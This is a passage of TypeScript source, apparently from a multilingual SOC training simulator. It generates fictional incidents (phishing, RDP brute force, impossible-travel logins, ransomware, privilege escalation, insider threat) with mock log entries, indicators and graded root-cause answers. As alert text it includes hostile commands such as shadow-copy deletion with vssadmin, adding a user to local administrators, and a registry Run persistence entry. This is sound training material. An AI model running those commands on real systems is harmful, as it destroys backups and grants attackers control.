            `Spoofed external email "hr-admin@nusantara-verify.xyz" link clicked by ${user.username}.`,
            `なりすましメール内のリンクを ${user.username} がクリックしました。`,
            `${user.username} 点击了仿冒发件人 "hr-admin@nusantara-verify.xyz" 的邮件链接。`,
          ),
          detail: L(
            `URL: https://${extDomain}/sso-reset | Resolved IP: ${extIp} | Referrer: NusaMail Client`,
            `URL: https://${extDomain}/sso-reset | Resolved IP: ${extIp} | Referrer: NusaMail Client`,
            `URL: https://${extDomain}/sso-reset | IP: ${extIp} | 参照元: NusaMail`,
            `URL: https://${extDomain}/sso-reset | 解析 IP: ${extIp} | 来源: NusaMail`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4624',
          source: 'NusaSSO-Identity',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Token OAuth baru diterbitkan untuk ${user.username} dari ${extIp} (${extGeo}).`,
            `New OAuth session token issued for ${user.username} from ${extIp} (${extGeo}).`,
            `${extIp} から ${user.username} 向けに新規OAuthトークンが発行されました。`,
            `外部 IP ${extIp} (${extGeo}) 为 ${user.username} 签发了新的 OAuth 会话令牌。`,
          ),
          detail: L(
            `Client: Unmanaged Linux/Headless | Source IP: ${extIp} | Normal Office IP: ${ep.ip} | Action: Lock account & block IP.`,
            `Client: Unmanaged Linux/Headless | Source IP: ${extIp} | Normal Office IP: ${ep.ip} | Action: Lock account & block IP.`,
            `端末: 未管理Linux | 送信元IP: ${extIp} | 通常社内IP: ${ep.ip} | 要アカウントロック＆IP遮断。`,
            `客户端: 未受管设备 | 源 IP: ${extIp} | 正常办公 IP: ${ep.ip} | 建议锁定账号并封禁 IP。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'browser.exe',
        localPort: 53112,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 92,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 2. BRUTE-FORCE LOGIN & REPEATED ACCESS ATTEMPTS
  // ---------------------------------------------------------------------------
  if (preset === 'bruteforce_rdp') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_01', 'marketing_pc_01', 'hrd_pc_02']);
    const failCount = 38 + Math.floor(Math.random() * 45);
    return {
      incident: baseCase({
        title: L(
          `Brute-Force RDP (${failCount}x Gagal) & Kompromi Akun di ${ep.hostname}`,
          `RDP Brute-Force (${failCount}x Failed) & Account Compromise on ${ep.hostname}`,
          `${ep.hostname} へのRDP総当たり攻撃 (${failCount}回失敗) と侵害`,
          `${ep.hostname} 遭遇 RDP 暴力破解 (${failCount}次失败) 及账号沦陷`,
        ),
        summary: L(
          `SIEM mencatat ${failCount}x gagal login RDP (EVT-4625) diikuti login sukses anomali (EVT-4624) dari ${extIp} (${extGeo}) pada akun ${user.username}.`,
          `SIEM logged ${failCount}x failed RDP attempts (EVT-4625) followed by an anomalous logon (EVT-4624) from ${extIp} (${extGeo}) on ${user.username}.`,
          `${extIp} から ${user.username} への${failCount}回のRDP失敗後、異常なログイン成功を検出。`,
          `SIEM 监测到来自 ${extIp} (${extGeo}) 对 ${user.username} 的 ${failCount} 次 RDP 失败尝试及随后的异常成功登录。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'TCP/3389 RDP'],
        iocs: [extIp, user.username, 'TCP/3389', 'EVT-4625', 'EVT-4624'],
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_bf_correct',
            label: L(
              `Serangan brute-force RDP dari IP eksternal ${extIp} berhasil membobol kredensial ${user.username}.`,
              `External RDP brute-force from ${extIp} compromised ${user.username} credentials.`,
              `外部IP ${extIp} からのRDP総当たり攻撃で ${user.username} の認証情報が侵害された。`,
              `外部 IP ${extIp} 发起的 RDP 暴力破解攻破了 ${user.username} 凭据。`,
            ),
            correct: true,
          },
          {
            id: 'rc_bf_wrong1',
            label: L(
              `${user.fullName} hanya salah mengetik password lokal saat masuk pagi.`,
              `${user.fullName} simply mistyped their local password during morning sign-in.`,
              `${user.fullName}が朝のログイン時にパスワードを打ち間違えただけ。`,
              `${user.fullName} 仅在早晨登录时输错密码。`,
            ),
            correct: false,
          },
          {
            id: 'rc_bf_wrong2',
            label: L(
              'Driver printer MFP-01 menyebabkan konflik sesi Remote Desktop.',
              'MFP-01 printer driver caused a Remote Desktop session conflict.',
              '複合機MFP-01のドライバがRDPセッションと競合した。',
              'MFP-01 打印机驱动导致远程桌面会话冲突。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[SIEM] Brute-force burst (${failCount}x EVT-4625) & RDP breach on ${ep.hostname} (${user.username}).`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4625',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `${failCount}x kegagalan login RDP berturut-turut dari IP eksternal ${extIp}.`,
            `${failCount}x consecutive failed RDP logon attempts from external IP ${extIp}.`,
            `外部IP ${extIp} から${failCount}回連続のRDPログイン失敗。`,
            `来自外部 IP ${extIp} 的 ${failCount} 次连续 RDP 登录失败。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Login RDP berhasil dari ${extIp} (${extGeo}) segera setelah brute-force!`,
            `RDP logon succeeded from ${extIp} (${extGeo}) immediately after brute-force!`,
            `総当たり攻撃直後に ${extIp} からRDPログイン成功！`,
            `暴力破解后紧接着来自 ${extIp} (${extGeo}) 的 RDP 登录成功！`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: tMinus2,
          channel: 'Security',
          level: 'Error',
          eventId: '4625',
          source: 'Microsoft-Windows-Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Audit Failure: ${failCount}x Bad Password via Logon Type 10 (RDP).`,
            `Audit Failure: ${failCount}x Bad Password via Logon Type 10 (RDP).`,
            `監査失敗: Logon Type 10 (RDP) で${failCount}回のパスワード不一致。`,
            `审核失败：Logon Type 10 (RDP) 出现 ${failCount} 次密码错误。`,
          ),
          detail: L(
            `Source IP: ${extIp} (${extGeo}) | Target Port: 3389 | Account: ${user.username}.`,
            `Source IP: ${extIp} (${extGeo}) | Target Port: 3389 | Account: ${user.username}.`,
            `送信元IP: ${extIp} (${extGeo}) | ポート: 3389 | アカウント: ${user.username}。`,
            `源 IP: ${extIp} (${extGeo}) | 目标端口: 3389 | 账号: ${user.username}。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4624',
          source: 'Microsoft-Windows-Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Login RDP berhasil mencurigakan (Type 10) setelah rangkaian brute-force.`,
            `Suspicious RDP logon succeeded (Type 10) immediately after brute-force burst.`,
            `総当たり攻撃直後に不審なRDPログイン (Type 10) が成功。`,
            `暴力破解爆发后紧接着出现可疑的 RDP (Type 10) 成功登录。`,
          ),
          detail: L(
            `Impossible Travel: Jakarta (${ep.ip}) vs ${extGeo} (${extIp}) dalam 2 menit. Blokir IP & kunci akun ${user.username}!`,
            `Impossible Travel: Jakarta (${ep.ip}) vs ${extGeo} (${extIp}) within 2 mins. Block IP & lock ${user.username}!`,
            `不可能な移動: 2分以内に社内LANと ${extIp} から接続。IP遮断とアカウントロック必須！`,
            `异地告警：2 分钟内同时出现内网与 ${extIp} 登录。请封禁 IP 并锁定 ${user.username}！`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'svchost.exe (TermService)',
        localPort: 3389,
        remoteIp: extIp,
        remotePort: 51882,
        domain: `tor-relay-${extIp.split('.')[3]}.unknown`,
        protocol: 'RDP',
        bytesOutKb: 340,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 3. SUSPICIOUS LOGIN FROM UNUSUAL LOCATION / DEVICE
  // ---------------------------------------------------------------------------
  if (preset === 'suspicious_login') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Login Anomali (Impossible Travel) Akun ${user.username}`,
          `Anomalous Login (Impossible Travel) on ${user.username}`,
          `${user.username} の異常ログイン（不可能な移動）`,
          `${user.username} 异地异常设备登录告警`,
        ),
        summary: L(
          `Akun ${user.username} tercatat login VPN dari perangkat asing (Android/Rooted) di ${extGeo} (${extIp}) saat ${user.fullName} sedang aktif di ${ep.hostname} (${ep.ip}).`,
          `Account ${user.username} authenticated via VPN from an unknown device (Android/Rooted) in ${extGeo} (${extIp}) while ${user.fullName} is active at ${ep.hostname} (${ep.ip}).`,
          `${user.fullName}が社内端末で稼働中にも関わらず、${extGeo} (${extIp}) の未登録端末からVPNログインが発生。`,
          `${user.fullName} 在办公室 ${ep.hostname} 在线期间，账号 ${user.username} 从 ${extGeo} (${extIp}) 的陌生设备通过 VPN 登录。`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [user.username, ep.hostname, 'NusaVPN Gateway'],
        iocs: [extIp, user.username, 'VPN-ImpossibleTravel', 'EVT-4624'],
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_sl_ok',
            label: L(
              `Sesi VPN ${user.username} dibajak dari perangkat asing di ${extGeo} (${extIp}) (Impossible Travel).`,
              `${user.username} VPN session hijacked from an unrecognized device in ${extGeo} (${extIp}) (Impossible Travel).`,
              `${extGeo} (${extIp}) の未承認端末による ${user.username} のVPNセッション乗っ取り。`,
              `${user.username} 的 VPN 凭据被位于 ${extGeo} (${extIp}) 的未知设备盗用（不可能旅行）。`,
            ),
            correct: true,
          },
          {
            id: 'rc_sl_w1',
            label: L(
              'Sinkronisasi jam NTP workstation terlambat 5 menit.',
              'Workstation NTP clock drift of 5 minutes.',
              '端末のNTP時刻同期が5分ずれているだけ。',
              '办公电脑 NTP 时间同步偏移 5 分钟。',
            ),
            correct: false,
          },
          {
            id: 'rc_sl_w2',
            label: L(
              'False positive karena pengguna berpindah dari Wi-Fi kantor ke kabel LAN.',
              'False positive from user switching from office Wi-Fi to LAN cable.',
              '社内Wi-Fiから有線LANへの切り替えによる誤検知。',
              '用户从办公 Wi-Fi 切换至有线网导致的误报。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[SIEM] Impossible Travel VPN alert for ${user.username} from ${extIp} (${extGeo}).`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: 'VPN-GW-01',
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Impossible Travel: Login VPN ${user.username} dari ${extIp} (${extGeo}) 4 menit setelah aktivitas LAN Jakarta.`,
            `Impossible Travel: VPN logon for ${user.username} from ${extIp} (${extGeo}) 4m after Jakarta LAN activity.`,
            `不可能な移動: ジャカルタLAN活動4分後に ${extIp} からVPNログイン成功。`,
            `异地异常：雅加达内网活跃 4 分钟后出现来自 ${extIp} (${extGeo}) 的 VPN 登录。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4769',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Permintaan tiket layanan Kerberos tidak biasa dari perangkat tak terdaftar (DeviceID: UNK-9941).`,
            `Unusual Kerberos service ticket request from unregistered device (DeviceID: UNK-9941).`,
            `未登録端末 (UNK-9941) からの不審なKerberosチケット要求。`,
            `来自未注册设备 (UNK-9941) 的异常 Kerberos 服务票据请求。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4624',
          source: 'NusaVPN-ZeroTrust',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Sesi VPN paralel dari perangkat non-korporat (${extGeo}) untuk ${user.username}.`,
            `Concurrent VPN session from non-corporate device (${extGeo}) for ${user.username}.`,
            `${user.username} に対し社外未登録端末 (${extGeo}) から同時VPN接続。`,
            `检测到 ${user.username} 来自非公司设备 (${extGeo}) 的并发 VPN 会话。`,
          ),
          detail: L(
            `Trusted Office IP: ${ep.ip} (Jakarta) | Foreign IP: ${extIp} (${extGeo}) | MFA Push: Bypassed via stolen cookie.`,
            `Trusted Office IP: ${ep.ip} (Jakarta) | Foreign IP: ${extIp} (${extGeo}) | MFA Push: Bypassed via stolen cookie.`,
            `社内IP: ${ep.ip} | 外部IP: ${extIp} (${extGeo}) | セッションCookie窃取によるMFA迂回の疑い。`,
            `内网 IP: ${ep.ip} | 外部 IP: ${extIp} (${extGeo}) | 疑似通过窃取 Cookie 绕过 MFA。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'NusaVPN-GW',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 58901,
        domain: `foreign-vpn-${extIp.split('.')[3]}.net`,
        protocol: 'HTTPS',
        bytesOutKb: 410,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 4. RANSOMWARE SIMULATION & ENCRYPTED FILE INDICATORS
  // ---------------------------------------------------------------------------
  if (preset === 'ransomware_sim') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_02', 'finance_pc_03', 'hrd_pc_01']);
    return {
      incident: baseCase({
        title: L(
          `DARURAT RANSOMWARE: Enkripsi Massal (.nusalock) di ${ep.hostname}`,
          `RANSOMWARE ALERT: Mass File Encryption (.nusalock) on ${ep.hostname}`,
          `ランサムウェア緊急警報: ${ep.hostname} で大量暗号化 (.nusalock)`,
          `勒索软件紧急告警：${ep.hostname} 正在批量加密文件 (.nusalock)`,
        ),
        summary: L(
          `Proses unsigned nusalock_crypt.exe menghapus Volume Shadow Copies (vssadmin) dan mengenkripsi 340+ dokumen departemen dengan ekstensi .nusalock! Isolasi ${ep.hostname} SEGERA, hentikan proses, karantina, blokir C2, hapus persistensi, & jalankan Deep Scan!`,
          `Unsigned process nusalock_crypt.exe deleted Volume Shadow Copies (vssadmin) and encrypted 340+ files as .nusalock! Isolate ${ep.hostname} IMMEDIATELY, kill process, quarantine binary, block C2, remove persistence & run Deep Scan!`,
          `未署名プロセス nusalock_crypt.exe がシャドウコピーを削除し340件以上を暗号化中！即座に端末隔離・プロセス終了・隔離・C2遮断・永続化削除・ディープスキャンを実施！`,
          `未签名进程 nusalock_crypt.exe 删除了卷影副本并正在加密 340+ 部门文件！请立即隔离 ${ep.hostname}、终止进程、查杀隔离、封禁 C2、清除持久化并运行深度扫描！`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L3',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'Mapped Share \\\\NAS-01\\Dept'],
        iocs: ['nusalock_crypt.exe', '.nusalock', 'vssadmin delete shadows', extIp, 'EVT-1116'],
        recommendEscalate: true,
        requiresQuarantine: true,
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresIsolate: true,
        requiresPersistenceRemoval: true,
        requiresDeepScan: true,
        minEvidenceCount: 2,
        rootCauseOptions: [
          {
            id: 'rc_ransom_ok',
            label: L(
              `Ransomware NusaLock.Gen mengeksekusi penghapusan shadow copy & enkripsi massal (.nusalock) dengan kunci C2 ${extIp}.`,
              `NusaLock.Gen ransomware deleted shadow copies & launched mass (.nusalock) encryption using C2 key exchange at ${extIp}.`,
              `ランサムウェア NusaLock.Gen がシャドウコピー削除と .nusalock 大量暗号化を実行 (C2: ${extIp})。`,
              `勒索软件 NusaLock.Gen 删除卷影副本并与 C2 (${extIp}) 通信实施批量 .nusalock 加密。`,
            ),
            correct: true,
          },
          {
            id: 'rc_ransom_w1',
            label: L(
              'Enkripsi disk BitLocker resmi sedang berjalan otomatis dari kebijakan IT.',
              'Authorized BitLocker full-disk encryption running via IT policy.',
              'ITポリシーによる正規BitLocker暗号化処理。',
              'IT 策略自动触发的正规 BitLocker 全盘加密。',
            ),
            correct: false,
          },
          {
            id: 'rc_ransom_w2',
            label: L(
              'Kompresi arsip ZIP biasa oleh pengguna untuk menghemat ruang SSD.',
              'Routine ZIP archiving by user to free up SSD storage.',
              'ユーザーによるSSD容量確保のための通常のZIP圧縮。',
              '用户日常清理磁盘空间的常规 ZIP 压缩操作。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[CRITICAL EDR] Mass file encryption (.nusalock) & vssadmin shadow deletion on ${ep.hostname}!`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4688',
          category: 'malware',
          severity: 'Critical',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            'Eksekusi vssadmin.exe delete shadows /all /quiet — indikator kuat ransomware!',
            'Executed vssadmin.exe delete shadows /all /quiet — high-confidence ransomware indicator!',
            'vssadmin.exe によるシャドウコピー全削除を検知 — ランサムウェアの強い兆候！',
            '检测到执行 vssadmin.exe 删除全部卷影副本 — 高置信度勒索软件指标！',
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-1116',
          category: 'malware',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `340+ file diubah menjadi *.nusalock & catatan tebusan READ_ME_DECRYPT.txt dibuat di ${ep.hostname}.`,
            `340+ files renamed to *.nusalock & ransom note READ_ME_DECRYPT.txt dropped on ${ep.hostname}.`,
            `${ep.hostname} で340件以上が *.nusalock に変更され身代金要求メモが作成されました。`,
            `${ep.hostname} 上超过 340 个文件被重命名为 *.nusalock 并释放了勒索信。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: tMinus2,
          channel: 'Security',
          level: 'Critical',
          eventId: '4688',
          source: 'Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'nusalock_crypt.exe',
          pid,
          sha256: sha,
          summary: L(
            'Proses unsigned nusalock_crypt.exe memanggil vssadmin.exe & mengenkripsi direktori Documents.',
            'Unsigned nusalock_crypt.exe spawned vssadmin.exe & began encrypting Documents.',
            '未署名 nusalock_crypt.exe が vssadmin.exe を起動しDocumentsを暗号化中。',
            '未签名进程 nusalock_crypt.exe 调用 vssadmin.exe 并开始加密文档目录。',
          ),
          detail: L(
            `PID: ${pid} | Command: nusalock_crypt.exe --threads 8 --ext .nusalock | SHA-256: ${sha} | C2 Key: ${extIp}:443`,
            `PID: ${pid} | Command: nusalock_crypt.exe --threads 8 --ext .nusalock | SHA-256: ${sha} | C2 Key: ${extIp}:443`,
            `PID: ${pid} | コマンド: nusalock_crypt.exe --ext .nusalock | SHA-256: ${sha} | C2: ${extIp}:443`,
            `PID: ${pid} | 命令行: nusalock_crypt.exe --ext .nusalock | SHA-256: ${sha} | C2: ${extIp}:443`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '7045',
          source: 'Service Control Manager',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: 'SYSTEM',
          summary: L(
            'Kunci Registry Run "NusaCryptBoot" ditambahkan agar enkripsi berlanjut setelah restart.',
            'Registry Run key "NusaCryptBoot" added to resume encryption after reboot.',
            '再起動後に暗号化を再開するレジストリRunキー「NusaCryptBoot」が登録されました。',
            '添加了注册表自启项 "NusaCryptBoot" 以便重启后继续加密。',
          ),
          detail: L(
            `Location: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\NusaCryptBoot -> C:\\ProgramData\\nusalock_crypt.exe`,
            `Location: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\NusaCryptBoot -> C:\\ProgramData\\nusalock_crypt.exe`,
            `場所: HKCU\\...\\Run\\NusaCryptBoot -> C:\\ProgramData\\nusalock_crypt.exe`,
            `位置: HKCU\\...\\Run\\NusaCryptBoot -> C:\\ProgramData\\nusalock_crypt.exe`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Ransom.NusaLock.Gen',
        filePath: 'C:\\ProgramData\\nusalock_crypt.exe',
        sha256: sha,
        severity: 'Critical',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'nusalock_crypt.exe',
        user: user.username,
        cpuPct: 92,
        memMb: 410,
        commandLine: `C:\\ProgramData\\nusalock_crypt.exe --ext .nusalock --c2 ${extIp}`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'nusalock_crypt.exe',
        localPort: 57204,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 2240,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'registry_run',
        name: 'NusaCryptBoot',
        location: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\NusaCryptBoot',
        detail: L(
          'Memicu ulang nusalock_crypt.exe otomatis setiap kali workstation di-reboot.',
          'Automatically re-launches nusalock_crypt.exe after workstation reboot.',
          '端末再起動後に nusalock_crypt.exe を自動再起動します。',
          '工作站重启后自动重新运行 nusalock_crypt.exe。',
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 5. PRIVILEGE ESCALATION & ACCESS ABUSE
  // ---------------------------------------------------------------------------
  if (preset === 'privilege_escalation') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Privilege Escalation: Akun ${user.username} Masuk Grup Domain Admins!`,
          `Privilege Escalation: ${user.username} Added to Domain Admins!`,
          `権限昇格: ${user.username} が Domain Admins グループに追加！`,
          `权限提升告警：普通账号 ${user.username} 被加入域管理员组！`,
        ),
        summary: L(
          `Eksploitasi token lokal (priv_escalator.exe) pada ${ep.hostname} menaikkan hak akses ${user.username} ke Local/Domain Administrators (EVT-4728) tanpa Change Request IT.`,
          `Local token exploit (priv_escalator.exe) on ${ep.hostname} elevated ${user.username} into Local/Domain Administrators (EVT-4728) without any IT Change Request.`,
          `${ep.hostname} でトークン悪用ツールにより ${user.username} が管理者グループへ不正昇格されました (EVT-4728)。`,
          `${ep.hostname} 上运行了提权工具 priv_escalator.exe，在无 IT 变更单的情况下将 ${user.username} 提权至管理员组 (EVT-4728)。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: ep.ip,
        scopeAssets: [ep.hostname, user.username, 'DC-01 Active Directory'],
        iocs: ['priv_escalator.exe', 'EVT-4728', 'EVT-4672', 'Domain Admins', user.username],
        recommendEscalate: true,
        requiresQuarantine: true,
        requiresProcessKill: true,
        requiresAccountLock: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_pe_ok',
            label: L(
              `Eksploitasi token lokal (priv_escalator.exe) menaikkan hak akses ${user.username} secara ilegal ke grup Administrator.`,
              `Local token exploit (priv_escalator.exe) illegally escalated ${user.username} into the Administrators group.`,
              `ローカル権限昇格ツール (priv_escalator.exe) が ${user.username} を不正に管理者権限へ昇格させた。`,
              `本地提权工具 priv_escalator.exe 非法将 ${user.username} 提升至管理员组权限。`,
            ),
            correct: true,
          },
          {
            id: 'rc_pe_w1',
            label: L(
              'Penambahan grup standar untuk instalasi printer kantor.',
              'Standard group membership addition for office printer setup.',
              '社内プリンター設定のための通常グループ追加。',
              '为安装办公打印机进行的常规权限组调整。',
            ),
            correct: false,
          },
          {
            id: 'rc_pe_w2',
            label: L(
              'Sinkronisasi rutin kebijakan GPO dari DC-01.',
              'Routine GPO policy refresh from DC-01.',
              'DC-01からの定期GPOポリシー更新。',
              '来自 DC-01 的例行组策略 (GPO) 同步。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[AD/SIEM] Unauthorized privilege escalation (EVT-4728) for ${user.username} on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4672',
          category: 'auth',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Hak istimewa SeDebugPrivilege & SeImpersonatePrivilege diberikan ke sesi ${user.username}.`,
            `Special privileges SeDebugPrivilege & SeImpersonatePrivilege assigned to ${user.username}.`,
            `${user.username} のセッションに SeDebugPrivilege/SeImpersonatePrivilege が付与されました。`,
            `检测到 ${user.username} 会话异常获得 SeDebugPrivilege 与 SeImpersonatePrivilege 特权。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4728',
          category: 'policy',
          severity: 'Critical',
          sourceIp: ep.ip,
          targetHost: 'DC-01.nusantara.local',
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Anggota ${user.username} ditambahkan ke grup keamanan global "Domain Admins" tanpa tiket persetujuan!`,
            `Member ${user.username} added to security-enabled global group "Domain Admins" without approval ticket!`,
            `承認チケットなしで ${user.username} が「Domain Admins」に追加されました！`,
            `未经审批工单，账号 ${user.username} 被加入全局安全组 "Domain Admins"！`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4728',
          source: 'Microsoft-Windows-Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: ep.ip,
          processName: 'priv_escalator.exe',
          pid,
          sha256: sha,
          summary: L(
            `Proses unsigned priv_escalator.exe menjalankan "net localgroup administrators ${user.username} /add".`,
            `Unsigned priv_escalator.exe executed "net localgroup administrators ${user.username} /add".`,
            `未署名 priv_escalator.exe が管理者グループ追加コマンドを実行。`,
            `未签名进程 priv_escalator.exe 执行了添加本地管理员命令。`,
          ),
          detail: L(
            `PID: ${pid} | Binary: C:\\Users\\Public\\priv_escalator.exe | SHA-256: ${sha} | Ticket Ref: NONE`,
            `PID: ${pid} | Binary: C:\\Users\\Public\\priv_escalator.exe | SHA-256: ${sha} | Ticket Ref: NONE`,
            `PID: ${pid} | パス: C:\\Users\\Public\\priv_escalator.exe | 変更承認: なし`,
            `PID: ${pid} | 路径: C:\\Users\\Public\\priv_escalator.exe | 审批单: 无`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'HackTool.TokenEscalator.Sim',
        filePath: 'C:\\Users\\Public\\priv_escalator.exe',
        sha256: sha,
        severity: 'Critical',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'priv_escalator.exe',
        user: 'SYSTEM',
        cpuPct: 18,
        memMb: 64,
        commandLine: `C:\\Users\\Public\\priv_escalator.exe --impersonate SYSTEM`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 6. INSIDER THREAT & SUSPICIOUS INTERNAL USER ACTIVITY
  // ---------------------------------------------------------------------------
  if (preset === 'insider_threat') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['marketing_pc_03', 'marketing_pc_04', 'hrd_pc_02']);
    return {
      incident: baseCase({
        title: L(
          `Insider Threat: Akses Massal Folder Rahasia oleh ${user.username} (${ep.hostname})`,
          `Insider Threat: Bulk Confidential Share Access by ${user.username} (${ep.hostname})`,
          `内部脅威: ${user.username} による機密共有フォルダ大量アクセス`,
          `内部威胁：${user.username} 越权批量拷贝公司机密文件`,
        ),
        summary: L(
          `Pengguna internal ${user.username} (${i18nHint(user.department)}) mengakses 180+ berkas rahasia di \\\\NAS-01\\Finance_Audit di luar lingkup pekerjaannya dan mengompresnya dengan bulk_archiver.exe.`,
          `Internal user ${user.username} accessed 180+ confidential files on \\\\NAS-01\\Finance_Audit outside their role scope and staged them via bulk_archiver.exe.`,
